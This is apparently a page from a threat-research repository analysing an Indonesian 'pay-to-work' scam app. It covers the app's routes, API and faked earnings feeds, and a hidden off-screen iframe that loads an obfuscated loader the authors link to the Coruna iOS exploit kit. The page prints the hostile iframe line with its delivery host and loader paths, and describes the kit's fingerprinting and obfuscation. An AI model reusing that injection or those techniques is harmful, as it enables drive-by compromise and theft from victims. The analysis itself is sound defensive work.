# Technical analysis

[← back to README](../README.md) · [← scheme](scheme.md)

Everything here was collected as an anonymous visitor on 2 December 2026 between 13:10 and 14:15 UTC. Hashes of every captured file are in [`evidence/SHA256SUMS.txt`](../evidence/SHA256SUMS.txt).

## 1. The web app

| Item | Value |
|---|---|
| Entry | `https://tpg199.com/` (identical on `https://tpg01.com/`) |
| Framework | uni-app (DCloud) H5 build, hash routing `#/pages/...` |
| Main bundle | `/static/js/index.82aae029.js`, 449,277 bytes, SHA-256 `c98671cb82ad9f9fab1631a25e9145e36823bfcc8d3e0cb75891811d665a230b` |
| Vendor bundle | `/static/js/chunk-vendors.25423efb.js` |
| DCloud AppID | `__UNI__FFB4B97` (in both bundles and in the analytics beacon to `tongji-collector.dcloud.net.cn`) |
| Languages | `id-ID` (default) and `en-US`; Chinese strings and comments remain in the bundle |
| Routes | 64 (list below) |
| Page title | `PG` |

`index.html` is 196 lines: a loading shell (`#pg-app-shell`) and, at the very top of `<head>`, the hidden iframe described in section 3.

### Routes

Grouped by area. Pinyin names point to Chinese-speaking developers: `renwu` (任务, task), `jifen` (积分, points), `jijin` (基金, fund), `lhj` (probably 老虎机 *laohuji*, slot machine).

| Area | Routes |
|---|---|
| Money in | `recharge/index` `recharge/bankpay` `recharge/ScanCode` `recharge/USDT` `recharge/indexDetail` |
| Money out | `withdraw/index` `withdraw/bankCard` `withdraw/wallet` `withdraw/mineWallet` `withdraw/editWallet` `withdraw/withdrawalMethod` `withdraw/withdrawalMethodUsdt` `my/addWithdrawalMethod` `my/bankCard` `my/editBankCard` |
| "Job" | `join/index` `task/index` `task/info` `task/makeMoney` `index/renwu` `my/jobDetail` `index/employeeManual` `my/employeeBenefits` `my/benefitsRecord` |
| Recruiting | `team/index` `team/teamList` `index/invite` `index/upgradeRewardLog` `my/comrecord` |
| Extras that keep money inside | `index/fund` `index/fundInfo` `index/popJijin` `index/charitable` `index/loveWelfare` `index/jifen` `index/pointExchange` `index/pointAddress` `index/score` `turntable/index` `lhj/index` |
| Account | `login/index` `register/index` `my/index` `my/info` `my/password` `my/passwordPay` `my/capital` `my/record` `my/jfRecord` `my/jjRecord` |

### Strings that prove intent

All copied from the main bundle; offsets are byte offsets.

<img src="img/inspect/01-job-guarantee.png" alt="Job Guarantee strings">

<img src="img/inspect/02-withdrawal.png" alt="Withdrawal strings">

What they show:

- **Pay to be hired.** `tx168` "Anda akan membayar Jaminan Kerja sebesar Rp {price} untuk bergabung dengan {grade}." and the top-up prompt when the balance is short.
- **Recruiting pays.** `Komisi Bawahan` (downline commission), `Hadiah Referral`, `Hadiah Peningkatan Tim ABC` (Team ABC upgrade reward), `Akumulasi Upgrade {count} Anggota Tim ABC`.
- **A leftover withdrawal stall.** The COSCOIN "tax department, 72 hours T+2" text, quoted almost word for word in a 2024 US regulator's Statement of Charges against Coscoin LLC ([scheme](scheme.md#the-promises)); in PG's bundle it is the body of a "Team Leader Responsibilities" modal. Separately, a `Pajak` field in the withdrawal form.
- **A reused kit.** A Thai baht rate (`"thb_rate":{"value":"36.59"}`) in the home-feed response, Indian `IFSC` in the bank form (next to a machine-translated "Pers Internasional Bersatu"), `USDT-TRC20` wallets, a stale brand name.

### API base URL

<img src="img/inspect/03-api-base.png" alt="API base URL logic">

The packaged app talks to `https://pgapi.vip/index.php/api/`; the web build talks to `api.` + the current host. Both names answer with the same backend (section 2).

## 2. The backend API

The app calls a PHP API under `/index.php/api/<Controller>/<action>` with `POST`. CORS is open (`access-control-allow-origin: *`). Endpoints the home page calls for an anonymous visitor:

| Endpoint | Anonymous result | What it reveals |
|---|---|---|
| `Login/init` | 200, config | country, currency, rates, every related host |
| `index/shouye` | 200, home feed | fake notices, "top earners", task list, timestamps |
| `Login/rules` | 200, promo list | "Special Benefits", "Building Blessings", "Regarding PG" with creation times |
| `news/index`, `index/zhiwei_hb` | `{"status":999,"info":"Invalid Token"}` | require a session |

### `Login/init`: the configuration

<img src="img/inspect/04-api-init.png" alt="Login/init">

Rupiah (`bizhong: "Rp"`), `smsCode: "62"`, `zone_offset_seconds: 25200` (UTC+7, Western Indonesia Time), `usdt_rate: "97"`, `auth_data` TRC20, and links to `pg-mr.com` (landing), `www.pgapp.work` (fake Play page), `oursupingyou.cc` (support chat), `pg1oss` (images), `wss://api.pgjob.net/ws/v2` (chat) and `tpg01.com/111.png` (background).

**Same backend, two names.** `POST https://api.tpg199.com/index.php/api/Login/init` and `POST https://pgapi.vip/index.php/api/Login/init` return byte-identical bodies (1,357 bytes) at the same moment. Both captures are in [`evidence/api/`](../evidence/api/).

### `index/shouye`: generated social proof

<img src="img/inspect/05-social-proof.png" alt="205 notices">

- `notice_list`: 205 entries, each "Congratulations to employee ******NNNNN for recommending {grade} to join and getting Rp {amount} referral reward!". Each grade maps to exactly one amount, 14 % of that grade's deposit in the handbook. The grades follow a fixed rotation and no entry has a timestamp ([details](scheme.md#the-referral-reward-ticker)).
- `shouyilist` and `rankinglist`: "top earners" with masked usernames and avatars from `/uploads/20260315/...`, the same handful of avatar files reused across entries.
- `rankinglist`: 200 entries across 13 levels (Intern, JR1–3, SR1–3, CR1–3, FE1–3); `shouyilist`: 150 entries whose "commission" repeats the ticker's six amounts.
- `video_url`: `https://www.pgapp01.vip/pg-in.mp4`, a 52 MB promo video on yet another domain under the same Cloudflare nameserver pair.
- `goodslist`: 10 "tasks", each a TripAdvisor CDN restaurant photo, commission `"2.100"` (the Intern rate an anonymous visitor sees; the handbook's per-task rate rises with the grade).
- `gundong`: one admin entry titled `首页介绍` ("home page introduction"), created **2025-01-09 05:23 UTC**. The backend is older than the March 2026 domains.

### `Login/rules`: promo calendar

| id | Title | Created (UTC) |
|---|---|---|
| 615 | Regarding PG | 2025-03-22 12:40 |
| 952 | Building Blessings | 2026-11-23 15:54 |
| 955 | Special Benefits | 2026-11-24 16:49 |

The images for these posts live in the OSS bucket; the Special Benefits image was replaced on 2026-12-01 16:50 UTC with a one-day event dated 2 December.

## 3. The hidden iframe

### Delivery

The first line of `index.html` on both `tpg199.com` and `tpg01.com`:

```html
<iframe id=__c2frame src=https://8822102659.sfefsege88.shop/s/8822102659
        style=position:fixed;width:0;height:0;left:-1000px;border:0></iframe>
```

<img src="img/screens/07-view-source-hidden-iframe.png" alt="view-source line 1">

Zero size, positioned off-screen, loaded before the app. In a mobile browser it continues to `/static/35f84f903156092fae6f232cc79fc288.html?ch=8822102659&s=tpg199.com`, which pulls `/cf-gate.css?v=10` and `/cf-gate.js?v=15` and posts to `/static/diag-panel`.

**Cloaking.** A plain `curl` of `/s/8822102659` returns an empty body, while a real mobile browser is taken on to the loader page. The loader page was retrieved with the `/s/` page as referrer, as a browser sends it; it also answers a direct request without a referrer.

<img src="img/inspect/06-network.png" alt="Network log">

### The loader page

SHA-256 `282768af270f926c1d1cf068352837079eeed7ac5f3240769abd6dd928a6259d` (59,912 bytes), as captured on 2 December; the page differs between fetches (a second copy, stored by the Wayback Machine on 2 December, is 60,279 bytes with the same markers), so match on the path and markers, not on this hash. Two parts:

**a) A readable telemetry layer** ("Hermes 上报层 / 诊断面板", Hermes reporting layer / diagnostic panel). With Chinese comments, it:

- hooks `XMLHttpRequest`, `fetch`, `atob` and the `Function` constructor and logs every call, including "模块执行" (module execution) with the length and first 50 characters of each module;
- collects user agent, platform, screen size, device memory, touch points, standalone mode and whether the page runs inside Telegram, Facebook or WeChat, and warns (in Chinese) that in-app browsers "pretend to be iPhone, copy the link into Safari";
- sends the log to `/static/diag-panel` (`sendBeacon` / `fetch keepalive`) and, **only on iOS**, sends image beacons to `/static/diag/<tag>`; a dated comment sets the limits: "2026-10-05 硬闸：非 iOS 最多 2 次回传" (hard limit: non-iOS at most 2 reports);
- wraps a global `qbrdr`, described as "**链子解密器**" (**chain decryptor**), with beacons on call, return and throw;
- ends with "面板已挂载，等待链子动作…" ("panel mounted, waiting for the chain to act…").

**b) An obfuscated framework** under `globalThis.Lwgums`: a table of base64-encoded modules keyed by 40-hex names, executed with `new Function(atob(...))`; strings stored as integer arrays decoded with `.map(x => {return String.fromCharCode(x ^ N);})`; integers written as XOR pairs; BigInt with a 39-bit mask (`549755813887`); a tiny `WebAssembly.Module` / `Instance` probe and `WebAssembly.Table`; a hidden MathML element (`<math style='display: none'><mrow mathcolor="blue"><mn>14</mn></mrow></math>`); `navigator.webdriver` and an IndexedDB Blob test (`indexedDB.open(<random>)`, `createObjectStore`, then a test for the error text "BlobURLs are not yet supported"); `RTCPeerConnection` / `RTCIceGatherer` checks; a string `ldm_mml_t` next to the MathML probe and a `!globalThis.WebGLRenderingContext` test; parsing of Safari's `Version/` token, with iOS version constants from 100000 to 170300 written as XOR pairs; resource names computed as `IM(e.p + M).substring(0,40)` from a 16-hex value set by `hnJNrf("9eb2b99484c8f631")`; and, in the outer script, status codes 0 / 1000 / 1001 / 1003 with version boundaries `13E4` / `16E4`.

<img src="img/inspect/07-loader.png" alt="Loader excerpts">

### Comparison with Coruna

Google's Threat Intelligence Group described **Coruna** (named so by its developers, per GTIG) on 4 March 2026: an iOS exploit kit with five chains and 23 exploits for iOS 13.0 – 17.2.1, seen "on fake Chinese websites mostly related to finance", delivered through "a hidden iFrame", and used by **UNC6691**, a financially motivated actor operating from China, to steal financial information. GTIG also reports that the kit has passed between several sets of users. cside published a teardown of the web framework on 8 March 2026 (updated 20 July 2026).

<img src="img/inspect/08-coruna-traits.png" alt="Trait comparison">

**Assessment.** The sfefsege88.shop loader matches the published Coruna web framework on every trait marked "match" in the table, including the less obvious ones: resource names derived from a hash of a 16-hex salt plus an ID, cut to 40 characters, the naming scheme both GTIG and cside describe; the status codes; the IndexedDB Blob test; the WebRTC check. It also has what reads as the Lockdown Mode check both write-ups mention (they describe the behaviour, not the mechanism).

**Differences.** The global name (`Lwgums`; cside's sample: `vKTo89`), the salt, and the 40-hex module names, which were not found in cside's published list. `sfefsege88.shop` is in neither write-up's indicators. The "Hermes" telemetry wrapper and the fake Cloudflare gate are described in neither. Reading: the same framework, a different build, with an operator-side wrapper added.

It is reasonable to treat `8822102659.sfefsege88.shop` as **Coruna-family exploit delivery infrastructure**. The UNC6691 attribution is GTIG's statement about the kit; nothing here identifies PG's operators as UNC6691. Not established: which exploits it serves, whether any device was compromised, or whether the scam operators run the kit themselves or rent the iframe slot. The next stages were not requested, because that would mean impersonating a vulnerable iPhone to an exploit server.

### The fake Cloudflare gate

`/cf-gate.js` (SHA-256 `320ea902a52194df780e356298c30c47a1ca74c1c8763f657839dcb28fa88188`) builds a pixel-level copy of Cloudflare's interstitial: "Just a moment…", "Performing security verification", a "Verify you are human" box with the Cloudflare logo, a random "Ray ID" and links to cloudflare.com. It switches to Chinese when the browser language is `zh`. Clicking it shows "Verifying…", "Verification successful", then posts `{cfGate:"pass"}` to the parent page and removes itself. The script contains no real check.

<img src="img/inspect/09-fake-cloudflare-gate.png" alt="Fake Cloudflare gate" width="600">

### How the layers were read

Statically, without running anything: the base64 blobs were decoded with Python, nested blobs decoded recursively, and the XOR-encoded string arrays decoded by applying the key in each `.map(...)` call. No code from the sample was executed; the fake Cloudflare page was rendered from the captured `cf-gate.js` only after reading it in full (it draws UI, loads a favicon and calls `postMessage`, nothing else).

Next: [infrastructure →](infrastructure.md)
